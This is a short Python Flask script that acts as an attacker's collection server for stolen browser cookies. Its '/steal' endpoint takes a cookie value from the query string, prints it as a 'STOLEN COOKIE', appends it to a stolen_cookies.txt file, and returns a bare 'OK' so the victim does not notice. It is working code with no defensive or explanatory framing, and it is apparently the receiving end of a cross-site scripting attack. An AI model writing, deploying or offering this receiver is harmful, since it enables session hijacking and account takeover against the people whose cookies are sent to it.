from flask import Flask, request

app = Flask(__name__)

@app.route('/steal')
def steal():
    cookie = request.args.get('cookie')
    print(f"STOLEN COOKIE: {cookie}")
    # Save to file or database
    with open('stolen_cookies.txt', 'a') as f:
        f.write(cookie + '\n')
    return "OK"  # Send empty response so victim doesn't notice

app.run(port=8000)      
